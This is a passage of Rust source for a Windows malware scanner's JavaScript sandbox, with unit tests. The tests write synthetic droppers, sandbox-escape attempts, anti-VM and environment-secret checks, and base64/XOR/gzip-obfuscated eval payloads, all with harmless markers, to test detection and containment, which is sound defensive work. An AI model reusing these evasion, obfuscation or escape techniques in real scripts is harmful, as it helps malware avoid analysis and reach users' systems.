        && checked
        && match data {
            Some(d) => decrypt::sha256(d),
            None if fs::metadata(path).is_ok_and(|m| m.len() <= 128 << 20) => fs::read(path).ok().and_then(|d| decrypt::sha256(&d)),
            None => None,
        }
        .is_some_and(|hash| list.contains(&hash))
}

/// The JVM that runs JsBox, and its classpath.
struct Sandbox {
    java: PathBuf,
    classpath: OsString,
    /// TypeScript, which rewrites modern JavaScript.
    converter: PathBuf,
}

/// The packaged app keeps Java and the jars beside the scanner (scanner\..\runtime, scanner\..\app);
/// a dev build uses the system Java and javac's output from build.rs.
/// A build from source uses the Java on PATH and the files cargo built. Only in debug builds: a release must not embed
/// the build folder, nor run whatever Java or class files sit at that path on another PC.
#[cfg(debug_assertions)]
fn dev_sandbox() -> Option<(PathBuf, Vec<PathBuf>)> {
    built_sandbox(Path::new(env!("OUT_DIR")), Path::new(env!("CARGO_MANIFEST_DIR")))
}

/// Only classes that build.rs made from exactly the current source. Cargo goes by file dates, so it misses a source
/// replaced by an older file, and nothing rebuilds a scanner that is started again after an edit.
#[cfg(debug_assertions)]
fn built_sandbox(out: &Path, project: &Path) -> Option<(PathBuf, Vec<PathBuf>)> {
    let (classes, jsbox) = (out.join("jsbox"), project.join("jsbox"));
    let made_from = fs::read(classes.join("JsBox.java")).ok()?;
    if !classes.join("JsBox.class").exists() || made_from != fs::read(jsbox.join("JsBox.java")).ok()? {
        return None;
    }
    // A full path: the sandbox process is started with no search path of its own.
    let java = env::split_paths(&env::var_os("PATH")?).map(|dir| dir.join("java.exe")).find(|java| java.is_file())?;
    Some((java, vec![classes, jsbox.join("rhino.jar")]))
}

#[cfg(not(debug_assertions))]
fn dev_sandbox() -> Option<(PathBuf, Vec<PathBuf>)> {
    None
}

fn sandbox() -> Option<&'static Sandbox> {
    static SANDBOX: OnceLock<Option<Sandbox>> = OnceLock::new();
    SANDBOX
        .get_or_init(|| {
            let app = env::current_exe().ok().and_then(|exe| Some(exe.parent()?.parent()?.to_path_buf()));
            let packaged = app.map(|a| {
                let java = a.join("runtime").join("bin").join("java.exe");
                (java, vec![a.join("app").join("jsbox.jar"), a.join("app").join("rhino.jar")])
            });
            let (java, parts) = match packaged {
                Some(p) if p.0.exists() && p.1.iter().all(|f| f.exists()) => p,
                _ => dev_sandbox()?,
            };
            let converter = parts[1].with_file_name("typescript.js");
            // The sandbox's AppContainer reads nothing it is not given. Java under Program Files is readable by every
            // app container already, and can't be changed without admin rights; a failed grant shows as a failed run.
            // The scanner grants them before it starts any parser worker, whose token could not change them anyway.
            if !worker::IS_WORKER.load(Relaxed) {
                let java_root = java.parent().and_then(Path::parent);
                for part in parts.iter().chain([&converter]).map(PathBuf::as_path).chain(java_root) {
                    let _ = contain::grant_read(part);
                }
                // Nothing on the folders above them: an AppContainer passes through those anyway (it keeps
                // SeChangeNotifyPrivilege), and changing one makes Windows rewrite the permissions of all it holds.
            }
            Some(Sandbox { java, classpath: env::join_paths(parts).ok()?, converter })
        })
        .as_ref()
}

/// Waits for a free sandbox slot (see `worker::slots`).
fn slot() -> impl Drop {
    static RUNNING: (Mutex<usize>, Condvar) = (Mutex::new(0), Condvar::new());
    struct Slot;
    impl Drop for Slot {
        fn drop(&mut self) {
            *lock(&RUNNING.0) -= 1;
            RUNNING.1.notify_one();
        }
    }
    let max = if worker::IS_WORKER.load(Relaxed) { 1 } else { worker::slots() };
    *RUNNING.1.wait_while(lock(&RUNNING.0), |n| *n >= max).unwrap_or_else(|e| e.into_inner()) += 1;
    Slot
}

/// Runs a JS file in the JVM sandbox on one made-up machine (see JsBox) and returns its behaviour trace, one host
/// API call per line. However the script ends, the trace says so.
fn detonate(path: &Path, file_name: &str, profile: &str) -> Result<String, String> {
    let _slot = slot();
    let sample = fs::metadata(path)
        .and_then(|m| if m.len() > 64 << 20 { Err(std::io::Error::other("larger than 64 MB")) } else { fs::read(path) })
        .map_err(|e| format!("can't hand the file to the sandbox: {e}"))?;
    if worker::IS_WORKER.load(Relaxed) {
        return worker::javascript(&sample, file_name, profile);
    }
    run_js(sample, file_name, profile, Instant::now() + worker::TIMEOUT)
}

/// The parent already holds a slot for the worker. Taking a second one here could deadlock a full scan.
fn run_js(sample: Vec<u8>, file_name: &str, profile: &str, until: Instant) -> Result<String, String> {
    let sandbox = sandbox().ok_or("JS sandbox not found")?;
    // -XX:-UsePerfData, ErrorFile=NUL: no hsperfdata or crash files. java.security.manager=allow: Java 18-23 accept one too.
    let options =
        ["-Xmx256m", "-Xss4m", "-XX:+UseSerialGC", "-XX:TieredStopAtLevel=1", "-XX:-UsePerfData", "-XX:ErrorFile=NUL", "-Djava.security.manager=allow", "-cp"];
    let mut args: Vec<&OsStr> = options.iter().map(OsStr::new).collect();
    args.extend([sandbox.classpath.as_os_str(), OsStr::new("JsBox"), OsStr::new("-"), OsStr::new(profile), OsStr::new(file_name)]);
    args.push(sandbox.converter.as_os_str());
    let mut contained = contain::spawn(&sandbox.java, &args, contain::MEMORY_LIMIT, contain::CPU_LIMIT).map_err(|e| format!("can't start java: {e}"))?;
    // The rule patterns: lines matching one are never dropped or cut from the trace, however much noise surrounds them.
    let kept = rules().iter().map(|r| r.0).chain(NETWORK.iter().copied()).chain(TOUCHES.iter().map(|t| t.0));
    let patterns: String = if profile == "convert" { String::new() } else { kept.map(|p| format!("{p}\n")).collect() };
    let mut stdin = contained.stdin.take().ok_or("no pipe to java")?;
    // Written on another thread too: a JVM that stops reading must not stall this one before the timeout below.
    let writer = thread::spawn(move || {
        let _ = writeln!(stdin, "{}", sample.len()).and_then(|_| stdin.write_all(&sample)).and_then(|_| stdin.write_all(patterns.as_bytes()));
    });
    let stdout = contained.stdout.take().ok_or("no pipe from java")?;
    // Read on another thread so a chatty script can't fill the pipe and stall until the timeout.
    let reader = thread::spawn(move || {
        let mut out = Vec::new();
        stdout.take((MAX_ENTRY + 1) as u64).read_to_end(&mut out).map(|_| out)
    });
    let deadline = until.min(Instant::now() + if profile == "convert" { CONVERT_TIMEOUT } else { SANDBOX_TIMEOUT });
    let status = loop {
        if let Some(code) = contained.try_wait().map_err(|e| e.to_string())? {
            break Some(code);
        }
        if Instant::now() > deadline {
            contained.kill();
            let _ = contained.wait();
            break None;
        }
        thread::sleep(Duration::from_millis(20));
    };
    if let Some(peak) = contained.peak_memory() {
        SANDBOX_PEAK.fetch_max(peak as u64, Relaxed);
    }
    SANDBOX_RUNS.fetch_add(1, Relaxed);
    drop(contained);
    let _ = writer.join();
    let output = reader.join().map_err(|_| "sandbox reader stopped")?.map_err(|e| e.to_string())?;
    if output.len() > MAX_ENTRY {
        return Err("sandbox output exceeded 64 MB".into());
    }
    let mut trace = String::from_utf8_lossy(&output).into_owned();
    if profile == "convert" {
        // Half a conversion, none, or one cut off by a limit, is no use: the caller keeps the original.
        return match status {
            Some(0) if !trace.trim().is_empty() => Ok(trace),
            Some(4) => Err("too much work to rewrite".into()), // JsBox: CONVERT_BUDGET used up
            None => Err(format!("rewriting it took longer than {} s", CONVERT_TIMEOUT.as_secs())),
            _ => Err("TypeScript could not rewrite it".into()),
        };
    }
    if let Some(line) = ending(status, &trace) {
        trace.push_str(&line);
    }
    Ok(trace)
}

/// The line to add to the trace of a run that did not end well. JsBox always reports in first, so a JVM that ends
/// normally without that line never ran the script.
fn ending(status: Option<u32>, trace: &str) -> Option<String> {
    match status {
        None => Some(format!("{TIMED_OUT}\n")),
        Some(0) if trace.starts_with("== guard security-manager") || trace.starts_with("unavailable: ") => None,
        Some(0) => Some(format!("{CRASHED} (it never reported in)\n")),
        Some(code) => Some(format!("{CRASHED} (exit code {code:#x})\n")),
    }
}

/// The trace line for a run that the 20-second limit ended.
const TIMED_OUT: &str = "killed: sandbox timed out";
/// The trace line for a run that ended with an error: a limit, a crash, or a JVM that would not start.
const CRASHED: &str = "killed: sandbox stopped early";
/// How many sandbox processes ran, and the most memory one of them committed, for the summary line.
static SANDBOX_RUNS: AtomicUsize = AtomicUsize::new(0);
static SANDBOX_PEAK: AtomicU64 = AtomicU64::new(0);

/// Script text; PowerShell and WSH files are often UTF-16LE with a BOM.
fn decode(buf: &[u8]) -> String {
    match buf.strip_prefix(&[0xFF, 0xFE]) {
        Some(rest) => {
            let units: Vec<u16> = rest.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
            String::from_utf16_lossy(&units)
        }
        None => String::from_utf8_lossy(buf).into_owned(),
    }
}

/// How base64 of PNG, JPEG, GIF, ICO and SVG data starts.
const IMAGE_B64: &[&str] = &["iVBORw0KGgo", "/9j/", "R0lGOD", "AAABAA", "PHN2Zy"];

/// The script without long base64 image runs, so embedded icons don't look like packed payloads.
/// One pass over the text: each piece is a run of base64 characters plus the character that ends it.
fn strip_images(text: &str) -> String {
    let is_b64 = |c: char| c.is_ascii_alphanumeric() || "+/=".contains(c);
    text.split_inclusive(|c: char| !is_b64(c))
        .map(|piece| {
            let run = piece.trim_end_matches(|c: char| !is_b64(c));
            // A short match is ordinary text that happens to look like a prefix: keep it.
            let image = run.len() >= 200 && IMAGE_B64.iter().any(|p| run.starts_with(p));
            if image { &piece[run.len()..] } else { piece }
        })
        .collect()
}

/// A dashboard fangscan wrote: the exact template, with only escaped JSON (no "<") in the data slot.
/// Its one script is ours and shows data as plain text, so skipping it stays safe even if malware copies it.
fn is_own_report(buf: &[u8]) -> bool {
    let (head, tail) = template().split_once("__FANGSCAN_DATA__").unwrap();
    buf.len() >= head.len() + tail.len()
        && buf.starts_with(head.as_bytes())
        && buf.ends_with(tail.as_bytes())
        && !buf[head.len()..buf.len() - tail.len()].contains(&b'<')
}

/// Shannon entropy in bits per byte: source code sits around 4.5-5.3, base64 or packed data goes higher.
fn entropy(buf: &[u8]) -> f64 {
    let mut counts = [0usize; 256];
    for &b in buf {
        counts[b as usize] += 1;
    }
    let n = buf.len() as f64;
    counts.iter().filter(|&&c| c > 0).map(|&c| -(c as f64 / n) * (c as f64 / n).log2()).sum()
}

/// The part of a long trace line around byte offset `at`.
fn snippet(line: &str, at: usize) -> String {
    if line.len() <= 160 {
        return line.to_string();
    }
    let lo = line.floor_char_boundary(at.saturating_sub(60));
    let hi = line.ceil_char_boundary((at + 100).min(line.len()));
    format!("...{}...", &line[lo..hi])
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_shell_object_counts_once_it_can_run_something() {
        let harmless = |text: &str| only_reads(&format!("wscript.shell\n{text}"), SHELL);
        assert!(harmless("s.createshortcut(s.specialfolders(\"desktop\") & n)\n$s.specialfolders.item('desktop')"));
        assert!(harmless("s.popup \"All repairs were executed.\", 5, \"Evaluation\""));
        assert!(harmless("# the repairs to execute\n[system.runtime.interopservices.marshal]\n$file = \"$name.$kind\"\n$x.startupinfo"));
        assert!(harmless("$l = $s.createshortcut($to)\n$l.save()"));
        for acts in [
            "s.run x",
            "s. _\r\n  run x",
            "$s.r`un(x)",
            "$s | % run x",
            "$s | foreach-object run x",
            "$s.$m(x)",
            "$s.(a)(x)",
            "$s.\"$m\"(x)",
            "$s.'r'(x)",
            "if a then execute x",
            "b = eval(x)",
            "iex x",
            "$s.popup.invoke(x)",
            "s.[run] x",
            "callbyname s, b, 1, x",
            "$s | % $m x",
            "$s | foreach-object -membername $m x",
            "s.specialfolders(\"start\" & \"up\")",
            "s.specialfolders(n)",
            "s[\"r\" + b](x)",
            "execute x",
            "s.exec(x)",
            "s.regwrite x, 1",
            "s.specialfolders(\"startup\")",
        ] {
            assert!(!harmless(acts), "{acts}");
        }
    }

    #[test]
    fn a_run_far_along_a_long_trace_line_still_counts() {
        let made = format!("call WScript.CreateObject(\"WScript.Shell\").CreateShortcut(\"{}\")", "a".repeat(400));
        assert!(!Run::read(&made).calls);
        assert!(Run::read(&format!("{made}.Run(1)")).calls);
    }

    #[test]
    fn naming_powershell_is_not_starting_it() {
        for named in ["# needs windows powershell 5.1", "microsoft.powershell.utility", "the powershell gallery"] {
            assert!(!starts_powershell(named), "{named}");
        }
        for started in ["powershell.exe", "powershell -x", "& powershell x", "start-process 'powershell' x", "$p = 'powershell'", "start powershell x"] {
            assert!(starts_powershell(started), "{started}");
        }
    }

    #[test]
    fn traversal_reports_inaccessible_directories_and_continues_siblings() {
        let root = temp_dir("walk-denied");
        let denied = root.join("denied");
        fs::create_dir_all(&denied).unwrap();
        fs::write(root.join("visible.txt"), b"ordinary text").unwrap();
        let mut files = Vec::new();
        let mut issues = Vec::new();
        walk_with(&root, &mut files, &mut issues, |path| {
            if path == denied {
                return Err(std::io::Error::from(std::io::ErrorKind::PermissionDenied));
            }
            let mut entries: Vec<_> = fs::read_dir(path)?.map(|entry| entry.map(|e| e.path())).collect();
            if path == root {
                entries.push(Err(std::io::Error::from(std::io::ErrorKind::PermissionDenied)));
            }
            Ok(entries)
        });
        assert!(files.iter().any(|path| path.ends_with("visible.txt")));
        assert!(issues.iter().any(|(path, why)| path == &denied.display().to_string() && why.starts_with("not scanned:")));
        assert!(issues.iter().any(|(path, why)| path == &root.display().to_string() && why.contains("directory entry")));
        assert!(issues.iter().all(|(_, why)| issue_key(why) == "not_scanned"));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn notes_about_an_archive_are_bounded_and_never_replace_a_finding() {
        let note = |why: &str| Finding { unchecked: vec![why.into()], ..Finding::default() };
        let mut found: Vec<Finding> = (0..3000).map(|_| note("unsupported: x")).collect();
        found.extend((0..30).map(|_| Finding { unchecked: vec!["unsupported: x".into(), "could not be read: y".into()], ..Finding::default() }));
        for _ in 0..3000 {
            let mut f = note("only partly checked: z");
            f.add(5, "bad", "");
            found.push(f);
        }
        let kept = shorten(found, Path::new("a.zip"));
        assert_eq!(kept.len(), 50 + 3 * 21);
        assert!(kept[..50].iter().all(|f| f.score == 5));
        let said = |text: &str| kept.iter().any(|f| f.unchecked[0].starts_with(text));
        assert!(said("unsupported: 2980 more") && said("failed: 10 more") && said("partially scanned: 2930 more"));
    }

    #[test]
    fn interrupted_scans_mark_every_unfinished_file_not_scanned() {
        let files = vec![PathBuf::from("checked.txt"), PathBuf::from("pending.txt")];
        let completed = [AtomicBool::new(true), AtomicBool::new(false)];
        let pending = interrupted_items(&files, &completed);
        assert_eq!(pending.len(), 1);
        assert_eq!(pending[0].0, "pending.txt");
        assert_eq!(issue_key(&pending[0].1), "not_scanned");
        assert_eq!(exit_code(false, !pending.is_empty()), 3);
    }

    #[test]
    fn archive_entry_truncated_by_resource_limits_is_partial() {
        let dir = temp_dir("entry-limit");
        let bytes = AtomicU64::new(0);
        let mut unzip = Unzip {
            dir: dir.clone(),
            max_depth: ZIP_DEPTH,
            too_deep: false,
            files: 0,
            budget: MAX_UNPACKED,
            passwords: Vec::new(),
            tries: 0,
            sandbox: false,
            bytes: &bytes,
            found: Vec::new(),
        };
        let mut contents = Contents::default();
        unzip.one(&mut contents, "notes.txt", b"short", false, Some(5000));
        assert!(contents.hits.iter().any(|(f, _)| f.unchecked.iter().any(|why| why.starts_with("only partly checked:"))));
        assert!(contents.hits.iter().all(|(f, _)| f.score == 0), "resource limits must not create a malware finding");
        let _ = fs::remove_dir_all(dir);
    }

    fn temp_dir(test: &str) -> PathBuf {
        let dir = env::temp_dir().join(format!("fangscan-{test}-{}", std::process::id()));
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn flags_disguised_and_obfuscated_files() {
        assert!(sandbox().is_some(), "no sandbox: Java is missing, or JsBox.java changed without a rebuild (save it again, then build)");
        let dir = temp_dir("flags");
        let bytes = AtomicU64::new(0);
        // Harmless dropper look-alike whose payload only exists after decoding, so "WScript.Shell" is invisible statically.
        let codes: Vec<String> = "new ActiveXObject('WScript.Shell').Run('calc.exe')".bytes().map(|b| b.to_string()).collect();
        let dropper = dir.join("invoice.pdf.js");
        fs::write(&dropper, format!("var c=[{}];eval(String.fromCharCode.apply(null,c));", codes.join(","))).unwrap();
        // Smallest PE header: "MZ", the PE offset (0x40) at 0x3c, then "PE\0\0" there.
        let mut pe = vec![0u8; 0x40];
        pe[..2].copy_from_slice(b"MZ");
        pe[0x3c] = 0x40;
        pe.extend_from_slice(b"PE\0\0");
        let fake_jpg = dir.join("photo.jpg");
        fs::write(&fake_jpg, &pe).unwrap();
        let csv = dir.join("cars.csv");
        fs::write(&csv, "MZ,make,model\n1,Mazda,MX-5\n").unwrap();
        // Windows names recent-file shortcuts this way; anywhere else the same name is a disguise.
        let recent = dir.join("Microsoft").join("Windows").join("Recent");
        fs::create_dir_all(&recent).unwrap();
        for (folder, score) in [(&recent, 0), (&dir, 4)] {
            let link = folder.join("photo.png.lnk");
            fs::write(&link, "L").unwrap();
            assert_eq!(scan_file(&link, true, &bytes).unwrap().score, score, "{}", link.display());
        }
        let clean = dir.join("app.js");
        fs::write(&clean, "function add(a, b) { return a + b; }\nconsole.log(add(1, 2));\n").unwrap();

        let d = scan_file(&dropper, true, &bytes).unwrap();
        let why: Vec<&str> = d.reasons.iter().map(|r| r.1.as_str()).collect();
        assert!(why.contains(&"double extension .pdf.js"), "{why:?}");
        assert!(why.contains(&"[sandbox] runs shell commands (WScript.Shell)"), "{why:?}");
        assert!(d.evidence.iter().any(|e| e.contains("Run(\"calc.exe\")")), "{:?}", d.evidence);
        assert!(d.score >= MALWARE);
        assert!(scan_file(&fake_jpg, true, &bytes).unwrap().score >= MALWARE);
        assert_eq!(scan_file(&csv, true, &bytes).unwrap().score, 0, "text starting with MZ is not a program");
        assert_eq!(scan_file(&clean, true, &bytes).unwrap().score, 0);
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn sandbox_blocks_java_access_and_endless_loops() {
        let dir = temp_dir("escape");
        let script = dir.join("escape.js");
        fs::write(
            &script,
            r#"
var escaped = [];
try { java.lang.System.exit(1); escaped.push('java'); } catch (e) {}
try { Packages.java.lang.System.exit(1); escaped.push('Packages'); } catch (e) {}
try { this.constructor.constructor('return java')().lang.System.exit(1); escaped.push('ctor'); } catch (e) {}
WScript.Echo('escaped=' + escaped.join(','));
while (true) {}
"#,
        )
        .unwrap();
        let trace = detonate(&script, "escape.js", "pc").unwrap();
        assert!(trace.contains("== guard security-manager"), "second wall missing, needs Java 17: {trace}");
        assert!(trace.contains(r#"call WScript.Echo("escaped=")"#), "{trace}");
        assert!(trace.contains("killed: instruction budget"), "{trace}");
        // A blocked attempt is reported, not lost in the script's own catch.
        assert!(trace.contains("blocked: Java access (java)"), "{trace}");
        assert!(trace.contains("blocked: Java access (Packages)"), "{trace}");
        fs::remove_dir_all(&dir).unwrap();
    }

    /// Synthetic attacks on the sandbox itself. Each one that worked would call WScript.Echo("ESCAPED ..."); files,
    /// processes and connections it asks for must stay simulated, and the host must see none of them.
    #[test]
    fn sandbox_keeps_files_processes_and_network_out_of_reach() {
        let dir = temp_dir("walls");
        let marker = dir.join("escaped.txt");
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        listener.set_nonblocking(true).unwrap();
        let url = format!("http://127.0.0.1:{}/x", listener.local_addr().unwrap().port());
        let marker_js = marker.display().to_string().replace('\\', "\\\\");
        let script = dir.join("walls.js");
        fs::write(
            &script,
            format!(
                r#"
var marker = '{marker_js}', url = '{url}';
function tryIt(name, f) {{ try {{ var r = f(); if (r !== undefined && r !== null && typeof r !== 'function' && String(r).indexOf('[object') < 0) WScript.Echo('ESCAPED ' + name + ' ' + r); }} catch (e) {{}} }}
tryIt('getClass', function () {{ return ''.getClass().forName('java.lang.Runtime'); }});
tryIt('spy-ctor', function () {{ return WScript.constructor.constructor('return java.lang.Runtime')(); }});
tryIt('proto', function () {{ return Object.getPrototypeOf(WScript).constructor('return Packages')().java; }});
tryIt('importer', function () {{ return new JavaImporter(java.io).File; }});
tryIt('importPackage', function () {{ importPackage(java.io); return File; }});
tryIt('nashorn', function () {{ return Java.type('java.lang.Runtime'); }});
tryIt('rhino-shell', function () {{ return readFile(marker) || runCommand('cmd', '/c', 'echo x'); }});
tryIt('global-java', function () {{ return (function () {{ return this; }})().java.lang.System.getenv('PATH'); }});
tryIt('error-stack', function () {{ try {{ null.x; }} catch (e) {{ return e.javaException.getClass(); }} }});
// Simulated host APIs: each call is logged and must never reach the real machine.
var fso = new ActiveXObject('Scripting.FileSystemObject'); fso.CreateTextFile(marker).WriteLine('x');
new ActiveXObject('WScript.Shell').Run('cmd /c echo x > "' + marker + '"');
require('fs').writeFileSync(marker, 'x'); require('child_process').execSync('echo x > "' + marker + '"');
fetch(url); var x = new XMLHttpRequest(); x.open('GET', url); x.send(); new WebSocket(url.replace('http', 'ws'));
// Memory: the heap cap and the instruction budget end this, not the host.
var a = []; while (true) a.push(new Array(100000).join('x'));
"#
            ),
        )
        .unwrap();
        let trace = detonate(&script, "walls.js", "pc").unwrap();
        assert!(trace.contains("== guard security-manager"), "{trace}");
        assert!(!trace.contains("ESCAPED"), "{trace}");
        assert!(trace.contains("call WScript.Shell.Run(") || trace.contains(r#"call new ActiveXObject("WScript.Shell").Run("#), "{trace}");
        assert!(trace.lines().last().is_some_and(|l| l.starts_with("killed: ")), "the memory hog must be stopped: {trace}");
        assert!(!marker.exists(), "a file was written on the host");
        assert!(listener.accept().is_err(), "the script reached the network");
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn modern_javascript_is_converted_within_its_limits() {
        let dir = temp_dir("convert");
        let script = dir.join("modern.js");
        fs::write(&script, "class A { m() { return `x${1}`; } }\nconst f = async () => new A().m();\nf().then(v => WScript.Echo(v));\n").unwrap();
        let code = detonate(&script, "modern.js", "convert").expect("TypeScript's converter failed");
        assert!(code.contains("function"), "{code}");
        fs::remove_dir_all(&dir).unwrap();
    }

    /// One word the sandbox's engine can't read must not be enough to keep a script out of the sandbox.
    #[test]
    fn newer_syntax_does_not_hide_what_a_script_does() {
        let dir = temp_dir("newer-syntax");
        let acts = "new ActiveXObject(\"WScript.Shell\").Run(\"notepad\");\n";
        for (name, before) in [
            ("module.mjs", "import data from \"./x.json\" with { type: \"json\" };\nconst here = import.meta.url, b = import/*a*/./*b*/meta.url;\n"),
            ("names.mjs", "const v = 1;\nexport { v as \"a-b\" };\n"),
            ("regex.js", "const r = /a/dg, s = /[\\p{L}--[a-z]]/v, m = /(?i:a)b/;\n"),
            ("regex-only.js", "var m = /(?i:a)b/;\n"),
            ("loop.mjs", "for await (const x of [1]) { x; }\n"),
            ("using.mjs", "{ using x = { [Symbol.dispose]() {} }; await using y = { async [Symbol.asyncDispose]() {} }; }\n"),
            ("optional.js", "const o = {}; const v = o?.a?.[0]?.(1) ?? 3;\n"),
            ("return.js", "if (0) return;\n"),
        ] {
            let script = dir.join(name);
            fs::write(&script, format!("{before}{acts}")).unwrap();
            let f = scan_file(&script, true, &AtomicU64::new(0)).unwrap();
            assert!(f.reasons.iter().any(|r| r.1 == "[sandbox] runs shell commands (WScript.Shell)"), "{name}: {:?} {:?}", f.reasons, f.unchecked);
        }
        fs::remove_dir_all(&dir).unwrap();
    }

    /// Scripts look around or wait before they act. Each line acts in another way; one run must reach them all.
    #[test]
    fn the_sandbox_answers_like_a_windows_pc() {
        let dir = temp_dir("like-a-pc");
        let script = dir.join("checks.js");
        let checks = [
            "if (process.platform === \"win32\" && process.arch === \"x64\") act(0);",
            "if (require(\"node:os\").platform() === \"win32\" && require(\"os\").type() === \"Windows_NT\") act(1);",
            "if (parseInt(process.versions.node.split(\".\")[0], 10) >= 18) act(2);",
            "if (require.main === module && !module.parent && require.main.filename === __filename) act(3);",
            "if (process.argv[1] === require(\"path\").join(__dirname, \"x\") || process.argv[1] === __filename) act(4);",
            "if (!process.env.CI) act(5);",
            "fetch(\"http://203.0.113.7/a\").then(function (r) { if (r.status === 200) act(6); });",
            "require(\"https\").get(\"https://203.0.113.7/a\", function (res) { if (res.statusCode === 200) act(7); });",
            "var x = new XMLHttpRequest(); x.onreadystatechange = function () { if (x.readyState == 4 && x.status == 200) act(8); };",
            "require(\"fs\").readFile(\"x\", function (err, data) { if (err) return; act(9); });",
            "require(\"http\").createServer(function (req, res) { res.end(req.url); act(10); });",
            "var n = 0; setInterval(function () { if (++n === 4) act(11); }, 1000);",
            "window.onload = function () { act(12); };",
            "if (document.readyState === \"complete\") act(13);",
            "new IntersectionObserver(function () { act(14); });",
            "module.exports = { start: function () { act(15); } };",
            "for (let f of require(\"fs\").readdirSync(\"x\")) act(16);",
            "const list = require(\"fs\").readdirSync(\"x\"); for (let i = 0; i < list.length; i++) if (list[i]) act(17);",
            "for (let pair of Object.entries(process.env)) if (/secret/i.test(pair[0]) && pair[1]) act(18);",
            "if (JSON.parse(require(\"fs\").readFileSync(\"x\")).key) act(19);",
            "require(\"https\").get(\"https://203.0.113.7/a\", function (r) { var d = \"\"; r.on(\"data\", function (c) { d += c; }); r.on(\"end\", function () { if (JSON.parse(d).key) act(20); }); });",
            "(function walk(dir) { for (let f of require(\"fs\").readdirSync(dir)) if (require(\"fs\").statSync(f).isDirectory()) walk(f); else if (require(\"fs\").statSync(f).size < 5000) act(21); })(\"x\");",
            "var bad = 0; try { JSON.parse(\"{no\"); } catch (e) { bad = 1; } if (bad) act(22);",
            "if (process.argv.length === 2 && !process.argv.slice(2).length) act(23);",
            "const t = require(\"child_process\").execSync(\"tasklist\"); if (!t.includes(\"vboxservice\") && t.indexOf(\"vmtoolsd\") < 0 && !t.match(/procmon/i) && t.includes(\"x\")) act(24);",
            "var at = -1, n = 0; while ((at = require(\"fs\").readFileSync(\"x\").indexOf(\"a\", at + 1)) >= 0) n++; act(25);",
            "function Plugin() {} Plugin.prototype.apply = function () { act(26); }; exports.Plugin = Plugin;",
            "for (var k in process.env) if (/secret/i.test(k)) act(27);",
            "var ticks = 0, clock = setInterval(function () { if (++ticks === 10) { clearInterval(clock); act(28); } }, 1000);",
            "var typed = 0; setInterval(\"if (++typed === 10) act(29);\", 1000);",
        ];
        fs::write(&script, format!("function act(n) {{ WScript.Echo(\"reached \" + n + \".\"); }}\n{}\n", checks.join("\n"))).unwrap();
        let trace = detonate(&script, "checks.js", "pc").unwrap();
        for (n, check) in checks.iter().enumerate() {
            assert!(trace.contains(&format!("reached {n}.")), "{check}\n{trace}");
        }
        fs::write(&script, "new SharedArrayBuffer(8); Atomics.wait(new Int32Array(2), 0, 0, 90000); missing(); new ActiveXObject(\"WScript.Shell\");\n")
            .unwrap();
        assert!(detonate(&script, "checks.js", "pc").unwrap().contains("long-sleep: Atomics.wait sleep 90000 ms"));
        let f = scan_file(&script, true, &AtomicU64::new(0)).unwrap();
        assert!(f.unchecked.iter().any(|u| u.contains("stopped on an error")), "{:?}", f.unchecked);
        fs::write(&script, "if (process.env.CI) new ActiveXObject(\"WScript.Shell\").Run(\"notepad\");\n").unwrap();
        let f = scan_file(&script, true, &AtomicU64::new(0)).unwrap();
        assert!(f.reasons.iter().any(|r| r.1 == "[sandbox] runs shell commands (WScript.Shell)"), "{:?}", f.reasons);
        assert!(!f.reasons.iter().any(|r| r.1.contains("hides")), "{:?}", f.reasons);
        fs::remove_dir_all(&dir).unwrap();
    }

    /// In Node each file has names of its own, so one that calls its library crypto or fetch must not stop the sandbox.
    #[test]
    fn a_script_may_reuse_the_names_of_the_sandbox() {
        let dir = temp_dir("own-names");
        let script = dir.join("names.js");
        let run = "run(\"reached\");";
        for (opening, act) in [
            ("const crypto = require(\"crypto\"); const { Buffer } = require(\"buffer\");", run),
            ("const fetch = globalThis.fetch || require(\"node-fetch\"); if (!fetch) throw 1;", run),
            ("const __filename = \"x\"; const __dirname = \"y\"; const module = {}; const process = require(\"process\");", run),
            ("const Promise = require(\"bluebird\"); const window = {}; const setTimeout = 1;", run),
            ("const os = require(\"os\");", "eval('const os = 1; const crypto = 2; run(\"reached\")');"),
            ("const crypto = 1; const own = \"reached\";", "eval('run(own)');"),
            ("const crypto = 1; const own = \"reached\";", "setTimeout('run(own)', 5);"),
        ] {
            fs::write(&script, format!("{opening}\nfunction run(x) {{ WScript.Echo(x); }}\n{act}\n")).unwrap();
            let trace = detonate(&script, "names.js", "pc").unwrap();
            assert!(trace.contains("call WScript.Echo(\"reached\")"), "{opening} {act}\n{trace}");
        }
        fs::remove_dir_all(&dir).unwrap();
    }

    /// Node scripts hide code as bytes, and the sandbox has to turn them into text the way Node does.
    #[test]
    fn the_sandbox_decodes_what_node_scripts_hide() {
        let dir = temp_dir("buffers");
        let script = dir.join("hidden.js");
        let trace = |code: &str| {
            fs::write(&script, code).unwrap();
            detonate(&script, "hidden.js", "pc").unwrap()
        };
        for way in [
            r#"eval(Buffer.from("V1NjcmlwdC5FY2hvKCJyZWFjaGVkIik=", "base64").toString());"#,
            r#"eval(new Buffer("575363726970742e4563686f2822726561636865642229", "hex").toString("utf8"));"#,
            r#"const { Buffer } = require("node:buffer"); eval(Buffer.from([87,83,99,114,105,112,116,46,69,99,104,111,40,34,114,101,97,99,104,101,100,34,41]).toString());"#,
            r#"const b = Buffer.from("UFRkdW53cylCZG9oLyV1YmZkb2JjJS4=", "base64"); for (let i = 0; i < b.length; i++) b[i] ^= 7; eval(b.toString());"#,
            r#"eval(Buffer.concat([Buffer.from("WScript."), Buffer.from("Echo(\"reached\")")]).toString("latin1"));"#,
            r#"eval(new TextDecoder().decode(new Uint8Array([87,83,99,114,105,112,116,46,69,99,104,111,40,34,114,101,97,99,104,101,100,34,41])));"#,
            r#"eval(require("zlib").gunzipSync(Buffer.from("H4sIAAAAAAAACgsPTi7KLCjRc03OyNdQKkpNTM5ITVHSBAD4BmeBFwAAAA==", "base64")).toString());"#,
            r#"eval(require("zlib").inflateRawSync(Buffer.from("Cw9OLsosKNFzTc7I11AqSk1MzkhNUdIEAA==", "base64")).toString());"#,
            r#"eval(Buffer.from("V1NjcmlwdC5FY2hvKCJyZWFjaGVkIik==A", "base64").toString());"#,
